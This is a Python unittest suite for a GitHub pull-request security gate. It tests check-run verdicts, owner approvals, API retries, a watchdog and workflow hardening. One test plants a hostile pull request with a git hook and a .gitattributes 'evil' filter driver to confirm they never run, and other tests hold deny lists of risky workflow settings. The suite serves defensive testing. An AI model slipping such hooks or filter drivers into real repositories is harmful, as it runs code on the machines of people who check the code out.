        return gate.poster(self.gh, self.cfg)(H1, conclusion, ext, 't', 's', None)

    def test_a_verdict_is_posted_once_when_two_runs_overlap(self):
        self.assertEqual(self.post(), 'posted')
        self.gh.checks[H1] = [check(APP_ID, gate.make_ext('clean', DG), conclusion='success')]      # the other run got there first
        self.assertEqual(self.post(), 'already recorded')
        self.assertEqual(len(self.gh.posts), 1)

    def test_a_different_verdict_is_still_posted(self):
        self.gh.checks[H1] = [check(APP_ID, gate.make_ext('clean', DG), conclusion='success')]
        self.assertEqual(self.post(gate.make_ext('review', DG), 'failure'), 'posted')
        self.assertEqual(self.post(gate.make_ext('clean', '0' * 16), 'success'), 'posted')

    def test_a_look_alike_check_from_another_app_cannot_stop_the_verdict(self):
        self.gh.checks[H1] = [check(15368, gate.make_ext('clean', DG), conclusion='success')]       # created by a pull request's own workflow
        self.assertEqual(self.post(), 'posted')

    def test_no_app_id_means_no_skipping(self):
        with mock.patch.dict(os.environ, {'SECURITY_GATE_APP_ID': ''}):
            self.gh.checks[H1] = [check(APP_ID, gate.make_ext('clean', DG), conclusion='success')]
            self.assertEqual(self.post(), 'posted')

    def test_a_crashed_inspection_is_tried_twice_then_fails_closed(self):
        calls, posted = [], []

        def fake_run(cmd, **kw):
            calls.append(cmd[-3:])
            return mock.Mock(returncode=1, stdout='boom\n')
        fake_gh = mock.Mock()
        fake_gh.get.return_value = {'head': {'sha': H1}}
        with mock.patch.object(gate.subprocess, 'run', fake_run), mock.patch.object(gate, 'RETRY_PAUSE', 0), \
                mock.patch.object(gate, 'github_for', return_value=fake_gh), \
                mock.patch.object(gate, 'poster', return_value=lambda *a, **k: posted.append(a)), \
                mock.patch.dict(os.environ, {'GH_TOKEN': 'x'}):
            rc = gate.cmd_run(mock.Mock(prs='[["cadcraft", 5]]'))
        self.assertEqual(rc, 1)
        self.assertEqual(len(calls), 2)
        self.assertEqual(posted[0][1], 'failure')
        self.assertEqual(gate.parse_ext(posted[0][2])['state'], 'error')

    def test_a_timeout_is_not_retried_and_fails_closed(self):
        calls, posted = [], []

        def fake_run(cmd, **kw):
            calls.append(1)
            raise gate.subprocess.TimeoutExpired(cmd, 1)
        fake_gh = mock.Mock()
        fake_gh.get.return_value = {'head': {'sha': H1}}
        with mock.patch.object(gate.subprocess, 'run', fake_run), mock.patch.object(gate, 'github_for', return_value=fake_gh), \
                mock.patch.object(gate, 'poster', return_value=lambda *a, **k: posted.append(a)), mock.patch.dict(os.environ, {'GH_TOKEN': 'x'}):
            self.assertEqual(gate.cmd_run(mock.Mock(prs='[["cadcraft", 5]]')), 1)
        self.assertEqual(len(calls), 1)
        self.assertEqual(posted[0][1], 'failure')

    def test_results_and_queue_are_written_to_the_run_summary(self):
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, 'summary.md')
            with mock.patch.dict(os.environ, {'GITHUB_STEP_SUMMARY': path}):
                gate.write_summary('## Queue\n\n1 to inspect')
                gate.write_summary('## Results')
            text = read(path)
        self.assertIn('## Queue', text)
        self.assertIn('## Results', text)


class ApiRetry(unittest.TestCase):
    def call(self, outcomes):
        seq = list(outcomes)

        def fake(req, timeout=0):
            o = seq.pop(0)
            if isinstance(o, Exception):
                raise o
            return mock.MagicMock(__enter__=lambda s: mock.Mock(read=lambda: o))
        with mock.patch.object(gate.urllib.request, 'urlopen', fake), mock.patch.object(gate.time, 'sleep') as sl:
            try:
                return gate.GitHub('o/n', 't').get('/x'), len(outcomes) - len(seq), sl.call_count
            except gate.InspectionError as e:
                return str(e), len(outcomes) - len(seq), sl.call_count

    def http(self, code, retry_after=None):
        h = {'Retry-After': retry_after} if retry_after else {}
        return gate.urllib.error.HTTPError('u', code, 'm', h, None)

    def test_a_server_error_is_retried_until_it_answers(self):
        self.assertEqual(self.call([self.http(502), self.http(503), b'{"a": 1}']), ({'a': 1}, 3, 2))

    def test_a_dropped_connection_is_retried(self):
        self.assertEqual(self.call([gate.urllib.error.URLError('reset'), b'{"a": 2}'])[0], {'a': 2})

    def test_it_gives_up_after_the_limit_and_says_so(self):
        msg, tries, _ = self.call([self.http(500)] * 4)
        self.assertEqual(tries, 4)
        self.assertIn('500', msg)

    def test_a_client_error_is_final(self):
        for code in (401, 403, 404, 422):
            msg, tries, _ = self.call([self.http(code), b'{}'])
            self.assertEqual(tries, 1, code)
            self.assertIn(str(code), msg)

    def test_a_rate_limit_waits_as_told(self):
        with mock.patch.object(gate.time, 'sleep') as sl:
            seq = [self.http(429, '7'), b'{"ok": 1}']

            def fake(req, timeout=0):
                o = seq.pop(0)
                if isinstance(o, Exception):
                    raise o
                return mock.MagicMock(__enter__=lambda s: mock.Mock(read=lambda: o))
            with mock.patch.object(gate.urllib.request, 'urlopen', fake):
                self.assertEqual(gate.GitHub('o/n', 't').get('/x'), {'ok': 1})
            self.assertGreaterEqual(sl.call_args[0][0], 7)


class Watchdog(unittest.TestCase):
    def run_(self, title, updated, conclusion='success', rid=1):
        return {'id': rid, 'display_title': title, 'conclusion': conclusion, 'updated_at': updated}

    def fake_self(self, runs=(), issues=()):
        f = mock.Mock()
        f.issues = [dict(i) for i in issues]
        f.calls = []
        f.get.side_effect = lambda path, **kw: {'workflow_runs': list(runs)} if '/runs' in path else f.issues
        f.post.side_effect = lambda path, body: f.calls.append(('POST', path, body))
        f.patch.side_effect = lambda path, body: f.calls.append(('PATCH', path, body))
        return f

    def test_only_a_complete_sweep_is_a_heartbeat(self):
        self.assertTrue(watchdog.is_full_sweep({'display_title': 'sweep (scheduled)'}))
        self.assertTrue(watchdog.is_full_sweep({'display_title': 'sweep (all/all)'}))
        self.assertFalse(watchdog.is_full_sweep({'display_title': 'sweep (cadcraft/63)'}))
        self.assertFalse(watchdog.is_full_sweep({'display_title': 'sweep (cadcraft/all)'}))
        self.assertFalse(watchdog.is_full_sweep({'display_title': 'Security inspection'}))

    def test_last_sweep_ignores_single_pull_request_runs_and_failures(self):
        now = watchdog._ts('2026-12-21T12:00:00Z')
        f = self.fake_self(runs=[self.run_('sweep (cadcraft/5)', '2026-12-21T11:59:00Z', rid=9),
                                 self.run_('sweep (scheduled)', '2026-12-21T11:58:00Z', 'failure', 8),
                                 self.run_('sweep (scheduled)', '2026-12-21T11:40:00Z', rid=7),
                                 self.run_('sweep (scheduled)', '2026-12-21T11:20:00Z', rid=6)])
        age, rid = watchdog.last_sweep(f, now)
        self.assertEqual((age, rid), (20 * 60, 7))
        self.assertEqual(watchdog.last_sweep(self.fake_self(runs=[]), now), (None, None))

    def test_assess(self):
        self.assertEqual(watchdog.assess(300, [], []), ([], True))
        self.assertFalse(watchdog.assess(None, [], [])[1])
        self.assertFalse(watchdog.assess(watchdog.MAX_SWEEP_MINUTES * 60 + 1, [], [])[1])
        probs, ok = watchdog.assess(60, [('cadcraft', 5, 90)], ['ports'])
        self.assertFalse(ok)
        self.assertEqual(len(probs), 2)
        self.assertTrue(any('cadcraft#5' in p for p in probs))

    def test_the_alert_is_opened_once_updated_when_it_changes_and_closed_on_recovery(self):
        problems = ['The last complete sweep finished 70 minutes ago (limit 45).']
        f = self.fake_self()
        self.assertEqual(watchdog.reconcile(f, problems, 4200, 7, '2026-12-21T12:00:00Z'), 'opened')
        self.assertEqual(f.calls[0][0:2], ('POST', '/issues'))
        body = f.calls[0][2]['body']
        issue = {'number': 3, 'title': watchdog.TITLE, 'body': body, 'user': {'login': watchdog.BOT}}
        f2 = self.fake_self(issues=[issue])
        self.assertEqual(watchdog.reconcile(f2, problems, 4200, 7, '2026-12-21T12:30:00Z'), 'unchanged')      # only the time differs
        self.assertEqual(f2.calls, [])
        self.assertEqual(watchdog.reconcile(f2, problems + ['cadcraft#5 has needed a verdict for 40 minutes (limit 30).'], 4200, 7, 'x'), 'updated')
        f3 = self.fake_self(issues=[issue])
        self.assertEqual(watchdog.reconcile(f3, [], 100, 8, '2026-12-21T13:00:00Z'), 'closed')
        self.assertEqual([c[0] for c in f3.calls], ['POST', 'PATCH'])
        self.assertEqual(f3.calls[1][2]['state'], 'closed')
        self.assertEqual(watchdog.reconcile(self.fake_self(), [], 100, 8, 'x'), 'ok')

    def test_an_issue_someone_else_opened_with_the_same_title_is_left_alone(self):
        other = {'number': 4, 'title': watchdog.TITLE, 'body': 'hi', 'user': {'login': 'someone'}}
        f = self.fake_self(issues=[other])
        self.assertIsNone(watchdog.find_issue(f))
        self.assertEqual(watchdog.reconcile(f, ['late'], 1, 1, 'x'), 'opened')
        pr_like = dict(other, user={'login': watchdog.BOT}, pull_request={})
        self.assertIsNone(watchdog.find_issue(self.fake_self(issues=[pr_like])))

    def test_waiting_pull_requests_are_found_only_after_the_limit(self):
        now = watchdog._ts('2026-12-21T12:00:00Z')
        cfg = dict(gate.load_config(), repositories=['cadcraft'])
        old = {'number': 5, 'created_at': '2026-12-21T09:00:00Z', 'updated_at': '2026-12-21T10:00:00Z'}
        new = {'number': 6, 'created_at': '2026-12-21T11:55:00Z', 'updated_at': '2026-12-21T11:55:00Z'}
        with mock.patch.object(gate, 'github_for', return_value=mock.Mock()), mock.patch.object(gate, 'open_pulls', return_value=[old, new]), \
                mock.patch.object(gate, 'needs_inspection', return_value=True):
            waiting, unlisted = watchdog.waiting_pulls(cfg, str(APP_ID), now)
        self.assertEqual(waiting, [('cadcraft', 5, 120)])
        self.assertEqual(unlisted, [])
        with mock.patch.object(gate, 'github_for', side_effect=gate.InspectionError('x')):
            self.assertEqual(watchdog.waiting_pulls(cfg, str(APP_ID), now), ([], ['cadcraft']))


class Sweep(unittest.TestCase):
    def setUp(self):
        self.cfg = gate.load_config()
        self.gh = FakeGitHub()
        self.pr = {'number': 5, 'state': 'open', 'user': AUTHOR, 'head': {'sha': H1}, 'base': dict(MAIN, sha=H0)}
        self.gh.pulls[5] = self.pr

    def needs(self):
        return gate.needs_inspection(self.gh, self.pr, self.cfg, APP_ID)

    def test_no_verdict_yet(self):
        self.assertTrue(self.needs())

    def test_a_check_with_the_same_name_from_another_app_is_not_a_verdict(self):
        # What a pull request can do: a workflow job called "Security inspection" (GitHub Actions' own app id).
        self.gh.checks[H1] = [check(15368, 'clean', conclusion='success')]
        self.assertTrue(self.needs())
        self.assertIsNone(gate.our_check(self.gh, H1, self.cfg, APP_ID))

    def test_clean_verdict_stands(self):
        self.gh.checks[H1] = [check(APP_ID, gate.make_ext('clean', DG), conclusion='success')]
        self.assertFalse(self.needs())

    def test_findings_wait_for_an_owner(self):
        self.gh.checks[H1] = [check(APP_ID, gate.make_ext('review', DG))]
        self.assertFalse(self.needs())
        self.gh.reviews[5] = [approve(H1)]
        self.assertTrue(self.needs())
        self.gh.reviews[5] = [approve(H1, digest='0' * 16)]            # an approval of something else changes nothing
        self.assertFalse(self.needs())

    def test_withdrawn_approval_reopens_it(self):
        self.gh.checks[H1] = [check(APP_ID, gate.make_ext('ack', DG, 'ddgconsultant'), conclusion='success')]
        self.gh.reviews[5] = [approve(H1)]
        self.assertFalse(self.needs())
        self.gh.reviews[5].append(review(OWNER, 'CHANGES_REQUESTED', H1))
        self.assertTrue(self.needs())

    def test_a_verdict_from_another_engine_or_policy_is_inspected_again(self):
        self.gh.checks[H1] = [check(APP_ID, 'v2.00000000.clean.' + DG, conclusion='success')]
        self.assertTrue(self.needs())
        self.gh.checks[H1] = [check(APP_ID, 'clean', conclusion='success')]          # the earlier engine's format
        self.assertTrue(self.needs())

    def test_the_stamp_follows_the_engine_and_the_policy(self):
        import hashlib
        pol = gate.analyze.load_policy()
        self.assertEqual(gate.STAMP, hashlib.sha1((gate.analyze.ENGINE_VERSION + pol['digest']).encode()).hexdigest()[:8])
        raw = open(os.path.join(ROOT, 'gate', 'policy.json'), encoding='utf-8').read()
        self.assertEqual(pol['digest'], hashlib.sha256(raw.encode('utf-8')).hexdigest()[:16])     # any edit to the policy changes it

    def test_an_error_is_retried_after_a_while_not_at_once(self):
        import time
        now = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())
        self.gh.checks[H1] = [check(APP_ID, gate.make_ext('error', '0' * 16), completed_at=now)]
        self.assertFalse(self.needs())
        self.gh.checks[H1] = [check(APP_ID, gate.make_ext('error', '0' * 16), completed_at='2026-01-01T00:00:00Z')]
        self.assertTrue(self.needs())

    def test_critical_and_incomplete_stay_until_a_new_commit(self):
        for st in ('critical', 'incomplete'):
            self.gh.checks[H1] = [check(APP_ID, gate.make_ext(st, DG))]
            self.gh.reviews[5] = [approve(H1)]
            self.assertFalse(self.needs(), st)

    def test_a_new_commit_has_no_verdict(self):
        self.gh.checks[H0] = [check(APP_ID, 'clean', conclusion='success')]      # the earlier head passed
        self.assertTrue(self.needs())                                           # the current head has nothing


class EndToEnd(GateCase):
    """inspect_pull against a local "origin", as the workflow runs it, with only the GitHub API replaced."""

    def pull(self, number=7):
        head = sh(self.repo.dir, 'git', 'rev-parse', 'HEAD')
        sh(self.repo.dir, 'git', 'update-ref', f'refs/pull/{number}/head', head)
        gh = FakeGitHub()
        gh.pulls[number] = {'number': number, 'state': 'open', 'user': AUTHOR, 'head': {'sha': head}, 'base': dict(MAIN, sha=self.repo.base)}
        gh.merge_base[head] = self.repo.base
        return gh, head

    def run_gate(self, gh, number=7):
        posted = []
        out = gate.inspect_pull(gh, number, self.cfg, lambda *a: posted.append(a), remote='file://' + self.repo.dir)
        return out, posted

    def test_clean_pull_request(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'export const b = 2;\n')
        self.repo.commit()
        gh, head = self.pull()
        out, posted = self.run_gate(gh)
        self.assertEqual([(p[0], p[1], gate.parse_ext(p[2])['state']) for p in posted], [(head, 'success', 'clean')])

    def test_verdict_is_on_the_inspected_commit_and_follows_new_commits(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'export const b = 2;\n')
        self.repo.commit()
        gh, first = self.pull()
        _, posted = self.run_gate(gh)
        self.assertEqual((posted[0][0], posted[0][1]), (first, 'success'))
        self.repo.write('app/new.js', 'export const b = 2;\nnew XMLHttpRequest();\n')       # a later commit on the same pull request
        self.repo.commit()
        gh2, second = self.pull()
        self.assertNotEqual(first, second)
        _, posted2 = self.run_gate(gh2)
        self.assertEqual((posted2[0][0], posted2[0][1], gate.parse_ext(posted2[0][2])['state']), (second, 'failure', 'review'))

    def test_head_moved_while_inspecting_posts_nothing(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'export const b = 2;\n')
        self.repo.commit()
        gh, head = self.pull()
        self.repo.write('app/new.js', 'fetch(u);\n')
        newer = self.repo.commit()
        sh(self.repo.dir, 'git', 'update-ref', 'refs/pull/7/head', newer)       # GitHub's ref is ahead of what the API said
        out, posted = self.run_gate(gh)
        self.assertEqual(posted, [])
        self.assertIn('skipped', out)

    def test_owner_approval_turns_findings_green_for_that_commit_and_that_digest_only(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'const r = fetch(url);\n')
        self.repo.commit()
        gh, head = self.pull()
        first = self.run_gate(gh)[1][0]
        self.assertEqual(first[1], 'failure')
        dg = gate.parse_ext(first[2])['digest']
        gh.reviews[7] = [approve(head, dg)]
        second = self.run_gate(gh)[1][0]
        self.assertEqual((second[1], gate.parse_ext(second[2])['state'], gate.parse_ext(second[2])['login']), ('success', 'ack', 'ddgconsultant'))
        gh.reviews[7] = [approve('c' * 40, dg)]                                      # another commit
        self.assertEqual(self.run_gate(gh)[1][0][1], 'failure')
        gh.reviews[7] = [approve(head, '1' * 16)]                                    # another set of findings
        self.assertEqual(self.run_gate(gh)[1][0][1], 'failure')
        gh.reviews[7] = [review(OWNER, 'APPROVED', head, 'looks good')]               # no digest named
        self.assertEqual(self.run_gate(gh)[1][0][1], 'failure')

    def test_an_approval_does_not_carry_over_to_a_later_commit_with_the_same_findings(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'const r = fetch(url);\n')
        first_head = self.repo.commit()
        gh, head = self.pull()
        dg = gate.parse_ext(self.run_gate(gh)[1][0][2])['digest']
        self.repo.write('app/other.js', 'export const z = 1;\n')                    # a later commit, the findings are the same
        self.repo.commit()
        gh2, second = self.pull()
        gh2.reviews[7] = [approve(first_head, dg)]                                   # approved the first commit only
        self.assertEqual(self.run_gate(gh2)[1][0][1], 'failure')

    def test_a_pull_request_that_moves_while_it_is_read_gets_no_verdict(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'export const b = 2;\n')
        self.repo.commit()
        gh, head = self.pull()
        real = gh.get
        calls = []

        def moving(path, **params):
            r = real(path, **params)
            if path == '/pulls/7':
                calls.append(1)
                if len(calls) >= 2:
                    r = dict(r, head={'sha': 'd' * 40})
            return r
        gh.get = moving
        out, posted = self.run_gate(gh)
        self.assertEqual(posted, [])
        self.assertIn('moved', out)

    def test_unrelated_history_fails_closed(self):
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'export const b = 2;\n')
        self.repo.commit()
        gh, head = self.pull()
        gh.merge_base[head] = ''
        _, posted = self.run_gate(gh)
        self.assertEqual((posted[0][1], gate.parse_ext(posted[0][2])['state']), ('failure', 'error'))

    def test_pull_request_against_another_branch_gets_no_verdict(self):
        # Otherwise a commit could be marked clean by comparing it with a branch that already holds its changes.
        self.repo.branch_from_base()
        self.repo.write('app/new.js', 'export const b = 2;\n')
        self.repo.commit()
        gh, head = self.pull()
        gh.pulls[7]['base'] = {'ref': 'feature', 'sha': self.repo.base, 'repo': {'default_branch': 'main'}}
        out, posted = self.run_gate(gh)
        self.assertEqual(posted, [])
        self.assertEqual(gate.open_pulls(gh), [])

    def test_closed_pull_request_is_left_alone(self):
        self.repo.branch_from_base()
        self.repo.commit()
        gh, head = self.pull()
        gh.pulls[7]['state'] = 'closed'
        self.assertEqual(self.run_gate(gh)[1], [])

    def test_nothing_from_the_pull_request_is_checked_out_or_run(self):
        # A hook, a filter driver and a .gitattributes in the pull request: none may run, no file may appear on disk.
        self.repo.branch_from_base()
        marker = os.path.join(self.tmp, 'RAN')
        self.repo.write('.gitattributes', '*.js filter=evil diff=evil\n')
        self.repo.write('.githooks/post-checkout', f'#!/bin/sh\ntouch {marker}\n', mode=0o755)
        self.repo.write('app/new.js', 'export const b = 2;\n')
        self.repo.commit()
        gh, head = self.pull()
        before = set(os.listdir(tempfile.gettempdir()))
        _, posted = self.run_gate(gh)
        self.assertFalse(os.path.exists(marker))
        self.assertEqual(posted[0][1], 'failure')                                # .gitattributes and the executable file are flagged
        left = [d for d in set(os.listdir(tempfile.gettempdir())) - before if d.startswith('inspect-')]
        self.assertEqual(left, [])                                               # the scratch folder is removed


class Files(unittest.TestCase):
    """The rule files and the workflow as they sit in this repository."""

    def test_policy_loads_and_names_its_version(self):
        cfg = gate.load_config()
        pol = cfg['policy']
        self.assertRegex(pol['policy_version'], r'^\d{4}-\d{2}-\d{2}\.\d+$')
        self.assertEqual(len(pol['digest']), 16)
        self.assertGreaterEqual(len(pol['tlds']), 20)
        self.assertEqual(gate.analyze.analyze_added([('x.js', 1, b'const a = 1;')], pol), [])

    def test_owner_and_repositories_are_configured(self):
        cfg = gate.load_config()
        self.assertEqual(cfg['ack_ids'], {508228})
        self.assertEqual(cfg['check_name'], 'Security inspection')
        self.assertEqual(cfg['owner'], 'getcadcraft')
        self.assertIn('cadcraft', cfg['repositories'])
        self.assertIn('security-gate', cfg['repositories'])
        self.assertEqual(len(cfg['repositories']), len(set(cfg['repositories'])))
        for name in cfg.get('extra_protected', {}):
            self.assertIn(name, cfg['repositories'])

    def test_only_listed_repositories(self):
        cfg = gate.load_config()
        for bad in ('website', '../cadcraft', 'cadcraft/../../x', ''):
            with self.assertRaises(gate.InspectionError):
                gate.for_repo(cfg, bad)
        for bad in ('[["website",1]]', '[["cadcraft","1"]]', '[["cadcraft",0]]', '[["cadcraft",true]]', '[63]', '{"a":1}', '[["cadcraft",1,2]]'):
            with self.assertRaises(gate.InspectionError):
                gate.parse_targets(bad, cfg)
        self.assertEqual(gate.parse_targets('[["cadcraft",63],[".github",2]]', cfg), [['cadcraft', 63], ['.github', 2]])

    def test_every_change_to_the_gate_repository_is_protected(self):
        cfg = gate.for_repo(gate.load_config(), 'security-gate')
        for p in ('README.md', 'gate/policy.json', 'gate/analyze.py', 'gate/pr_inspect.py', 'anything/else.txt'):
            self.assertTrue(any(rx.search(p) for _, rx in cfg['protected']), p)
        plain = gate.for_repo(gate.load_config(), 'cadcraft')
        self.assertFalse(any(rx.search('app/shell.js') for _, rx in plain['protected']))
        for p in ('Cargo.toml', 'src-tauri/build.rs', 'CMakeLists.txt', 'pyproject.toml'):
            self.assertTrue(any(rx.search(p) for _, rx in plain['protected']), p)

    def test_codeowners_covers_everything(self):
        self.assertRegex(read(os.path.join(ROOT, '.github/CODEOWNERS')), r'(?m)^\*\s+@ddgconsultant\b')

    def workflows(self):
        return {os.path.basename(p): read(p) for p in glob.glob(os.path.join(ROOT, '.github/workflows/*.yml'))}

    def test_actions_are_pinned_to_commits(self):
        for name, text in self.workflows().items():
            for m in re.finditer(r'(?m)^\s*-?\s*uses:\s*(\S+)', text):
                self.assertRegex(m.group(1), r'^[\w.-]+/[\w./-]+@[0-9a-f]{40}$', f'{name}: {m.group(1)} is not pinned to a commit')

    def test_watchdog_workflow_shape(self):
        code = '\n'.join(l for l in self.workflows()['security-watchdog.yml'].split('\n') if not l.lstrip().startswith('#'))
        for bad in ('pull_request', 'workflow_run', 'id-token', 'secrets.', 'actions/cache', 'download-artifact', 'checks: write', 'contents: write'):
            self.assertNotIn(bad, code, bad)
        self.assertRegex(code, r'(?m)^permissions:\s*\{\}\s*$')
        self.assertIn('issues: write', code)
        self.assertIn('schedule:', code)
        self.assertRegex(code, r"if: github\.ref == 'refs/heads/main'")

    def test_trusted_workflow_shape(self):
        self.assertEqual(sorted(self.workflows()), ['security-inspection.yml', 'security-watchdog.yml'])
        text = self.workflows()['security-inspection.yml']
        code = '\n'.join(l for l in text.split('\n') if not l.lstrip().startswith('#'))
        self.assertNotIn('pull_request', code)                                   # neither pull_request nor pull_request_target
        self.assertNotIn('workflow_run', code)
        self.assertIn('schedule:', code)
        self.assertRegex(code, r'(?m)^permissions:\s*\{\}\s*$')
        self.assertNotRegex(code, r'head\.(sha|ref)|head_branch|head_sha|refs/pull')   # it never names a pull request's code
        self.assertNotIn('actions/cache', code)
        self.assertNotIn('download-artifact', code)
        self.assertNotIn('secrets.', code)                                       # no stored key: the app token comes by OIDC
        self.assertEqual(code.count('id-token: write'), 1)
        find_job = code.split('\n  inspect:\n')[0]
        self.assertNotIn('id-token', find_job)
        self.assertRegex(code, r"(?m)^    if: github\.ref == 'refs/heads/main'")


if __name__ == '__main__':
    unittest.main(verbosity=1)
